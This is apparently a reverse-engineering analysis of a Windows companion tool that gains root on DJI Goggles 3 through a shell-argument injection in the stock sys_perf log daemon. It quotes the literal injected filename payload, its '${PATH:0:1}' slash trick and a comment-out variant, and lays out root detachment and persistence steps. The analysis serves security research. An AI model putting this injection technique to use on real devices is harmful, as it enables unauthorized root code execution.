# F19 — g3 Goggles 3 bootstrap: exact mechanism

**Subject:** how the g3 companion obtains code execution on a DJI Goggles 3
**Source binary:** `g3Companion-Windows-x64.exe`, 3,171,840 bytes
`sha256 cf0131318059b00595ccf8ce1697e7c3324364e2013e0cf8a3a66efc6b7ea764`
(identical to the server's own `/v1/companion/release` manifest value)
**Method:** ordered printable-string readout of `.rdata`, region `0x00256000`–`0x00259000`
Regenerate: `python work/readout_stock.py > work/stock-region.txt`
**Date:** 2026-12-02
**Provenance discipline:** every string below is quoted at its file offset.
Any claim that is *reconstruction* rather than *literal* is marked **[INFERRED]**.

---

## 0. Summary

g3 does not use a memory-corruption exploit, a crypto break, or a forged signature.
It uses a **shell-argument injection against DJI's stock `sys_perf` log pipeline.**

A filename of the form

```
ktop.log.999999;x=${PATH:0:1};sh ${x}tmp${x}v
```

is written into the goggles' log directory. DJI's own privileged log-processing daemon
interpolates that filename into a shell command without quoting it. The `;` terminates
DJI's command; `${PATH:0:1}` reconstructs a `/` that the filesystem forbidden in a filename;
the result is `sh /tmp/v` running as **root**.

First root is used to install a self-sustaining privileged upload channel
(`/blackbox/upgrade/g3-upload-*` over DJI's DCS protocol), after which the injection
is never needed again.

---

## 1. Preconditions — the device must be in a known state

Before touching anything, g3 validates the target. Literal strings:

| Offset | String |
|---|---|
| `0x002578a3` | `[ "$(id -u)" = 0 ] \|\| exit 3` |
| `0x00257863` | `[ "$(getprop ro.build.version.incremental)" = ` |
| `0x002578eb` | `[ "$(getprop ro.product.device)" = ` |
| `0x00257854` | `[ "$flight" = ` |
| `0x00257824` | `case "$flight" in 0\|1\|2\|3) ;; *) exit 3 ;; esac` |
| `0x00257805` | `flight=$(cat /blackbox/system/sys_perf/emmc_index) \|\| exit 3` |
| `0x00257666` | `[ -e /blackbox/system/sys_perf/cur_flight_is_"$flight" ] \|\| exit 3` |
| `0x00257693` | `[ ! -e /tmp/latest_flight_system_path ] && [ ! -L /tmp/latest_flight_system_path ] \|\| exit 3` |

Property names used as comparison operands:

| Offset | String |
|---|---|
| `0x00257af3` | `ro.build.version.incremental` |
| `0x00257b43` | `ro.product.device` |
| `0x00257ac3` | `emmc_index` |
| `0x00257ad3` | `/tmp/latest_flight_system_path` |
| `0x00257a83` | `/system/build.prop` |
| `0x00257a9b` | `/system/etc/sys_perf_common.conf` |

Failure messages that reveal the intended model:

| Offset | String |
|---|---|
| `0x00257b13` | `Stock build differs from the observed target.` |
| `0x00257b5b` | `Unsupported stock Android build.` |
| `0x00257c1b` | `Unsupported sys_perf configuration.` |
| `0x00257c43` | `Invalid active flight index.` |
| `0x00257d0b` | `Active flight changed before preparation.` |
| `0x00257d3b` | `Active flight changed before dispatch.` |
| `0x00257e33` | `Physical USB target changed after stock identity read.` |

**Conclusion:** this is firmware-profile-targeted. It pins
`ro.product.device` and `ro.build.version.incremental` to specific Goggles 3 builds.
A DJI update breaks it until the tool is updated. This is a maintained exploit,
not a generic one.

Mount-sanity check before execution:

| Offset | String |
|---|---|
| `0x00257555` | `for m in /system /vendor; do` |
| `0x00257572` | `/system/xbin/busybox awk -v m="$m" '$2==m {n++; if ($4 ~ /(^\|,)ro(,\|$)/ && $4 !~ /(^\|,)rw(,\|$)/) r++} END {exit !(n==1 && r==1)}' /proc/mounts \|\| exit 3` |

Asserts `/system` and `/vendor` each appear exactly once and are `ro` (not `rw`) —
i.e. stock, unmodified partitions.

---

## 2. The log directory is audited before use

Literal fragments, in file order:

```
0x002577d0  # begin full log guard
0x00257725  for f in "/blackbox/system/sys_perf/$flight/"ktop.log.*; do
0x00257734   [ -e "$f" ] || continue
0x0025774d   [ -f "$f" ] && [ ! -L "$f" ] || exit 3
0x00257775   count=$((count+1)); [ "$count" -le 256 ] || exit 3
0x002577a9   case "$f" in
0x00257416   n=${f##*/}; n=${n#ktop.log.}; archived=0
0x00257440   case "$n" in *.tar.gz) n=${n%.tar.gz}; archived=1 ;; esac
0x0025747b   case "$n" in ''|*[!0-9]*) exit 3 ;; esac
0x002574a5   [ "${#n}" -le 10 ] || exit 3
0x002574c3   [ "$archived" = 0 ] || continue
0x002574e4   case "$n" in 1000000|1000001|1000002) continue ;; esac
0x0025751c   [ "$n" -lt 999999 ] || exit 3
0x00257403   ) continue ;; esac
0x00257540  # end full log guard
```

Read: every file matching `ktop.log.*` in the active flight directory must

- be a regular file, not a symlink (`[ ! -L "$f" ]`)
- number at most 256
- have a suffix that is purely numeric, ≤ 10 chars, and **< 999999**

If any file fails, `exit 3` — the tool refuses to run.

**This guard is g3's, not DJI's.** It exists to guarantee the log directory is pristine
before a file with a *deliberately non-conforming* name (`…999999;…`) is placed there.
It is an anti-collision and anti-prior-injection check: no leftovers from a previous
attempt, no attacker-planted symlink to trick the write.

**The `*.tar.gz` branch is the giveaway.** It tells you DJI's daemon *compresses* these
logs — which is where the filename reaches a shell.

---

## 3. The injection

Two payload literals are present:

| Offset | Literal |
|---|---|
| `0x00257c7b` | `ktop.log.999999;x=${PATH:0:1};sh ${x}tmp${x}v` |
| `0x00257c6b` | `;# .999999` |

### Why it is shaped like that

```
ktop.log.999999      legal-looking log filename, passes a casual inspection
;                    terminates DJI's command  <-- the injection
x=${PATH:0:1}        x becomes "/"  (first character of $PATH)
sh ${x}tmp${x}v      ->  sh /tmp/v
```

`${PATH:0:1}` is the core trick. **A filename cannot contain `/`** — that byte is the
path separator, so `sh /tmp/v` cannot be written as a filename. Expanding `$PATH` and
taking its first character yields `/` at runtime, after the filesystem has already
accepted the name.

Corroborating literal: `/tmp/v` exists independently at offset `0x0025716f`.

The `;# .999999` variant (`;` followed by a shell comment) is the fallback for a quoting
context where DJI's command has trailing arguments after the filename that must be
commented out rather than executed.

### Where the filename lands

| Offset | String |
|---|---|
| `0x00256d53` | `/blackbox/system/sys_perf/` |
| `0x00257b8b` | `/blackbox/system/sys_perf` |
| `0x00257cfb` | `cur_flight_is_` |
| `0x00257ac3` | `emmc_index` |

`sys_perf` config keys, read from `/system/etc/sys_perf_common.conf` (`0x00257a9b`):

| Offset | Key |
|---|---|
| `0x00257b83` | `enable` |
| `0x00257bab` | `log_path` |
| `0x00257bbb` | `log_flights_num` |
| `0x00257bd3` | `log_slices_num` |
| `0x00257beb` | `compress_threshold` |
| `0x00257c03` | `log_rollback_period` |

**[INFERRED]** `compress_threshold` is the trigger: when accumulated `ktop.log.*` volume
crosses it, DJI's root sys_perf daemon compresses the logs, building a shell/tar command
that includes the filename. g3 pre-loads enough content to cross the threshold, or
waits for rotation. This is the standard, publicly documented DJI goggles rooting route.
The daemon itself lives on the goggles and is not in this binary — **confirming the
unquoted interpolation requires the device.**

---

## 4. Staging: a checksummed USTAR archive

| Offset | String |
|---|---|
| `0x00256f33` | `USTAR numeric overflow.` |
| `0x00256f53` | `Bootstrap USTAR name or link exceeds its bound.` |
| `0x00256f83` | `Invalid bootstrap archive member.` |
| `0x00256fdb` | `Bootstrap archive exceeds bound.` |
| `0x00256fd3` | `ustar` |
| `0x00256fab` | `abcdefghijklmnopqrstuvwxyz0123456789_.-` |
| `0x00256ec3` | `Invalid bootstrap shell text.` |
| `0x00257003` | `DCS operation was not acknowledged; no replay attempted.` |
| `0x0025706b` | `Invalid or excessive DCS directory listing.` |
| `0x002570eb` | `DCS archive upload was not acknowledged; transfer abandoned.` |
| `0x0025712b` | `Bootstrap archive checksum unavailable.` |
| `0x00257153` | `DCS archive import failed.` |
| `0x0025716f` | `/tmp/v` |
| `0x00257177` | `.once` |
| `0x00257183` | `/data/export/exist/` |
| `0x0025719b` | `/blackbox/upgrade/` |

The payload is a USTAR archive with a strict member-name alphabet
(`a-z0-9_.-`), a bounded size, no absolute paths and no links. It is sha256-verified
before execution:

| Offset | String |
|---|---|
| `0x00257611` | `h=$(/system/xbin/busybox sha256sum ` |
| `0x002573ef` | `[ "${h%% *}" = ` |
| `0x00257643` | ` ] \|\| exit 3` |

`${h%% *}` takes the first whitespace-separated field of `sha256sum` output — the digest,
not the filename.

**[INFERRED]** One archive member is the bootstrap script, recorded to `/tmp/v`, which is
what the injected `sh /tmp/v` executes. `.once` suggests single-use semantics.

---

## 5. Root execution and detachment

| Offset | String |
|---|---|
| `0x00257293` | ` EXIT; echo $$ > /acct/tasks \|\| exit 3; echo $$ > /dev/cpuctl/tasks \|\| exit 3; /system/xbin/busybox awk -F: '$2=="cpu" && $3=="/" {c++} $2=="cpuacct" && $3=="/" {a++} END {exit !(c==1 && a==1)}' /proc/self/cgroup \|\| exit 3; /system/bin/sh ` |
| `0x002573bb` | ` ] \|\| exit 3` / `nohup /system/bin/sh -c ` |
| `0x0025738b` | ` </dev/null >/dev/null 2>&1 &` |
| `0x00257383` | `trap ` |
| `0x002573a9` | `trap - EXIT` |
| `0x0025792b` | `#!/system/bin/sh` |
| `0x0025793c` | `set -eu` |
| `0x00257944` | `umask 077` |
| `0x00257910` | `mkdir -m 700 ` |

Sequence:

1. `trap … EXIT` installs a cleanup handler.
2. The process is moved into the root `cpu` **and** `cpuacct` cgroups by writing its own
   PID to `/acct/tasks` and `/dev/cpuctl/tasks`. If that fails, `exit 3`.
3. `awk` over `/proc/self/cgroup` asserts both controllers resolved to exactly one
   `/` group each. Prevents running in a compromised or nested cgroup.
4. `trap - EXIT` clears the handler (so nothing tears down the work).
5. `nohup /system/bin/sh -c … </dev/null >/dev/null 2>&1 &` — detached, no TTY, no
   inherited fds, survives the parent.

`set -eu`, `umask 077`, `mkdir -m 700` — hostile-environment hygiene.

---

## 6. Persistence: no second exploit

| Offset | String |
|---|---|
| `0x0025723b` | `/blackbox/upgrade/g3-upload-launch` |
| `0x00257263` | `g3-upload-capsule` |
| `0x0025727b` | `g3-upload-core` |
| `0x0025719b` | `/blackbox/upgrade/` |
| `0x00256d23` | `/data/export/imported/` |
| `0x00256d3b` | `/data/export/exported/` |
| `0x00256d73` | `/tmp/g3-stock-bootstrap.owner` |
| `0x0025806b` | `/blackbox/export_tmp/` |
| `0x00258083` | `g3-removal-` |
| `0x00258093` | `g3-bootstrap-` |

After bootstrap, subsequent installs go through `/blackbox/upgrade/g3-upload-*`
over **DCS**, DJI's own file-transfer protocol:

| Offset | String |
|---|---|
| `0x0025621b` | `USB write failed during DJI file transfer` |
| `0x0025627b` | `Timed out waiting for the DJI file-transfer response.` |
| `0x00256393` | `DJI receiver rejected the upload request.` |
| `0x002563c3` | `DJI receiver negotiated unsafe file-transfer parameters.` |
| `0x0025644b` | `DJI file-transfer fragment exceeded the retransmission limit.` |
| `0x002564db` | `DJI receiver rejected the final MD5.` |
| `0x00256503` | `DUML request expired before a device connection was available.` |
| `0x00257f63` | `DUML frame exceeds V1 length` |
| `0x00256023` | `Stock sender requested an unexpected file or transfer mode.` |
| `0x0025609b` | `Stock sender changed an already received fragment.` |
| `0x00256103` | `Stock status file checksum or request did not verify.` |

Two-layer integrity: **MD5** at the DJI transfer layer, **SHA-256** at the g3 bundle
layer. Fragment-tracking with retransmission and lost-list ACK handling.

Short DCS opcodes present: `vbx vbb vbc vbi vbl vbm vbs vbk vbr`, and profile/suffix
tokens `all`, `bci`, `.json`, `.sh`, `.txt`, `.tar`, `.once`.

---

## 7. Evidence exfiltration

| Offset | String |
|---|---|
| `0x002580ab` | `/data/export/exported/g3_evidence.json` |
| `0x00256823` | `Core evidence route packet has an invalid length.` |
| `0x0025685b` | `Core evidence route packet is not hex.` |
| `0x00256883` | `Core evidence route packet is not the approved command.` |
| `0x00257a13` | `DCS return route was not written.` |
| `0x00257a3b` | `DCS route probe failed.` |

"is not the approved command" implies an allowlist — the return channel accepts exactly one
permitted command, hex-encoded, length-bounded.

---

## 8. Result: what this means

### The device has no trust boundary toward the USB host

The companion gets **root shell** and **arbitrary file write** on the goggles. Any host
that speaks the same USB protocol can do what the companion does. There is no
device-side authentication of the PC.

### The plugin "seal" is therefore not a device control

Plugin delivery uses the same channel. Nothing in this binary gates it on a signature
checked *on the device*. The gate is entirely server-side: g3's relay sends the bytes
only to an entitled account.

**Stated honestly:** this is absence of evidence in the strings, not proof of absence.
A verifier could exist in a stripped symbol or be invoked by the on-device g3 core,
which is not in this binary.

### Legal / risk posture

The tool roots **the owner's own device**, using a documented DJI design flaw, via an
installer the vendor supplies and documents. It is not malware, does not target the PC,
and contacts only `g3.technology` and `dji.com`.

Risk to the owner: boot loop or brick if interrupted mid-write (hence the
`.once` marker, `owner` file, `effect_uncertain` handling and no-retry-on-ambiguity
messages elsewhere in the binary); warranty void; DJI update breaks the tool until
re-maintained.

---

## 9. What would confirm the remaining [INFERRED] items

1. **DJI sys_perf daemon** on a rooted Goggles 3 — `/system/bin/*`, `/system/etc/init/`,
   the `sys_perf` service. Look for the unquoted `$f` / `tar` invocation.
   This is the one hop not provable from the Windows binary.
2. **`g3-upload-core` contents** — what lands in `/data/export/imported/`, where the
   g3 plugin loader lives, and whether it verifies anything.
3. **Plugin load path** — read the on-device loader as root and check for a signature gate.

All three need the hardware on a bench. None are answerable from the website.
